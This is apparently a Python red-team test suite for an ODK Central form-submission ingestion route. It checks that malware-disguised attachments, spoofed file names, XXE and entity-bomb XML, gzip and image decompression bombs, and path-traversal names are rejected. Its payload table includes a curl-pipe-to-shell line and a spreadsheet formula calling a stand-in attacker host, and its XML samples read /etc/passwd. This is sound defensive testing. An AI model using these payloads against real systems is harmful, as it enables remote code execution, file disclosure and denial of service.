"""Red-team suite for the form-capture ingestion route (phone -> ODK Central -> Opsyn).

Every test plays the attacker: a collector (or anyone holding a setup code) controls the submission XML, the
attachment bytes, the attachment names and the content types Central reports. Each test asserts the SECURE
outcome, so a failure is an open hole. Attacks are inert byte patterns (magic numbers / markers), never live malware.
"""
import gzip
import struct
import sys
import unittest
import zlib
from dataclasses import replace

import httpx

from app.modules.field_collection.central import CentralAdapter, CentralError
from app.modules.field_collection.receipts import Attachment, ReceiptError, prepare_receipt
from tests.unit.test_field_collection_central import config
from tests.unit.test_field_collection_receipts import INSTANCE, receipt_inputs


def png(width=4, height=4):
    ihdr = struct.pack('>IIBBBBB', width, height, 8, 2, 0, 0, 0)
    chunk = struct.pack('>I', len(ihdr)) + b'IHDR' + ihdr + struct.pack('>I', zlib.crc32(b'IHDR' + ihdr))
    return b'\x89PNG\r\n\x1a\n' + chunk + b'\x00\x00\x00\x00IEND\xaeB`\x82'


def jpeg(width=4, height=4):
    sof = b'\xff\xc0' + struct.pack('>HBHHB', 11, 8, height, width, 1) + b'\x01\x11\x00'
    return b'\xff\xd8\xff\xe0\x00\x10JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00' + sof + b'\xff\xd9'


PAYLOADS = {  # name -> (bytes, declared type): inert markers of each malware family
    'windows_exe': (b'MZ\x90\x00' + b'\x00' * 60 + b'This program cannot be run in DOS mode', 'image/jpeg'),
    'linux_elf': (b'\x7fELF\x02\x01\x01' + b'\x00' * 40, 'image/png'),
    'shell_script': (b'#!/bin/sh\ncurl http://attacker.invalid/x | sh\n', 'text/plain'),
    'html_script': (b'<html><script>fetch("/api/v1/auth/me").then(r=>r.text()).then(alert)</script>', 'text/plain'),
    'svg_script': (b'<?xml version="1.0"?><svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>', 'image/png'),
    'android_apk_zip': (b'PK\x03\x04\x14\x00\x00\x00\x08\x00' + b'AndroidManifest.xml', 'application/octet-stream'),
    'office_macro_ole': (b'\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1' + b'\x00' * 40 + b'VBA', 'application/octet-stream'),
    'pdf_with_javascript': (b'%PDF-1.7\n1 0 obj<</OpenAction<</S/JavaScript/JS(app.alert(1))>>>>endobj\n%%EOF',
                            'application/pdf'),
    'windows_lnk_shortcut': (b'L\x00\x00\x00\x01\x14\x02\x00' + b'\x00' * 40, 'application/octet-stream'),
    'csv_formula': (b'=HYPERLINK("http://attacker.invalid","click")\n', 'text/csv'),
}


def attack(photo=None, report=None, photo_name='photo.png', report_name='report.txt'):
    artifact, scope, source = receipt_inputs()
    xml = source.xml.replace(b'photo.png', photo_name.encode()).replace(b'report.txt', report_name.encode())
    attachments = (Attachment(photo_name, *(photo or (png(), 'image/png'))),
                   Attachment(report_name, *(report or (b'measured loss 0.2 dB', 'text/plain'))))
    return prepare_receipt(artifact, scope, replace(source, xml=xml, attachments=attachments))


class MaliciousAttachments(unittest.TestCase):
    def test_baseline_clean_photo_and_report_are_accepted(self):
        self.assertEqual(attack().issues, ())

    def test_malware_disguised_as_the_photo_is_flagged(self):
        for name, payload in PAYLOADS.items():
            with self.subTest(payload=name):
                self.assertTrue(attack(photo=payload).issues, f'{name} accepted as a photo')

    def test_malware_in_the_free_file_field_is_flagged(self):
        for name, payload in PAYLOADS.items():
            if name == 'csv_formula':
                continue  # plain text: allowed as evidence, neutralised at download (see the download tests)
            with self.subTest(payload=name):
                self.assertTrue(attack(report=payload).issues, f'{name} accepted as a report file')

    def test_executable_or_spoofed_names_are_flagged(self):
        for name in ('invoice.pdf.exe', 'photo.scr', 'update.apk', 'run.bat', 'x.ps1', 'page.html', 'pic.svg',
                     'photo‮gpj.exe', 'pho​to.png', 'report⁦.txt'):
            with self.subTest(name=name):
                try:
                    issues = attack(report_name=name).issues
                except ReceiptError:
                    continue  # refused outright is also secure
                self.assertTrue(issues, f'{name!r} accepted')

    def test_decompression_bomb_images_are_flagged(self):
        for bomb in (png(100_000, 100_000), jpeg(65_000, 65_000)):
            with self.subTest(size=len(bomb)):
                self.assertTrue(attack(photo=(bomb, 'image/png')).issues, 'gigapixel image accepted')


class MaliciousXml(unittest.TestCase):
    def test_entity_bombs_and_external_entities_never_expand(self):
        artifact, scope, source = receipt_inputs()
        for xml in (b'<?xml version="1.0"?><!DOCTYPE d [<!ENTITY a "aaaaaaaaaa"><!ENTITY b "&a;&a;&a;&a;&a;">]><data>&b;</data>',
                    b'<?xml version="1.0"?><!DOCTYPE d [<!ENTITY x SYSTEM "file:///etc/passwd">]><data>&x;</data>'):
            result = prepare_receipt(artifact, scope, replace(source, xml=xml))
            self.assertIn('invalid_xml', result.issues)
            self.assertEqual(result.reported_values, {})

    def test_deeply_nested_xml_does_not_crash_the_server(self):
        artifact, scope, source = receipt_inputs()
        depth = 200_000
        xml = b'<data>' + b'<a>' * depth + b'</a>' * depth + b'</data>'
        limit = sys.getrecursionlimit()
        try:
            result = prepare_receipt(artifact, scope, replace(source, xml=xml[:2 * 1024 * 1024]))
        except RecursionError:
            self.fail('deep nesting crashed receipt preparation')
        finally:
            sys.setrecursionlimit(limit)
        self.assertTrue(result.issues)


class MaliciousCentralResponses(unittest.IsolatedAsyncioTestCase):
    async def test_gzip_bomb_attachment_is_bounded_after_decompression(self):
        artifact, _, source = receipt_inputs()
        bomb = gzip.compress(b'\x00' * (64 * 1024 * 1024))  # 64 MiB that compresses to ~64 KiB

        def handler(request):
            path = request.url.path
            if path.endswith('.xml'):
                return httpx.Response(200, content=source.xml)
            if path.endswith('/attachments'):
                return httpx.Response(200, json=[{'name': 'photo.png', 'exists': True}])
            if '/attachments/' in path:
                return httpx.Response(200, content=bomb, headers={'content-encoding': 'gzip', 'content-type': 'image/png'})
            return httpx.Response(200, json={'instanceId': INSTANCE, 'currentVersion': {'instanceId': INSTANCE}})
        async with CentralAdapter(config(), transport=httpx.MockTransport(handler)) as adapter:
            with self.assertRaises(CentralError):
                await adapter.capture_submission(artifact, INSTANCE)

    async def test_traversal_attachment_names_from_central_are_refused(self):
        artifact, _, source = receipt_inputs()
        for name in ('../../etc/passwd', '..\\..\\x', 'a/b.png', '..', 'x\x00.png'):
            def handler(request, name=name):
                path = request.url.path
                if path.endswith('.xml'):
                    return httpx.Response(200, content=source.xml)
                if path.endswith('/attachments'):
                    return httpx.Response(200, json=[{'name': name, 'exists': True}])
                return httpx.Response(200, json={'instanceId': INSTANCE, 'currentVersion': {'instanceId': INSTANCE}})
            async with CentralAdapter(config(), transport=httpx.MockTransport(handler)) as adapter:
                with self.subTest(name=name), self.assertRaises(CentralError):
                    await adapter.capture_submission(artifact, INSTANCE)
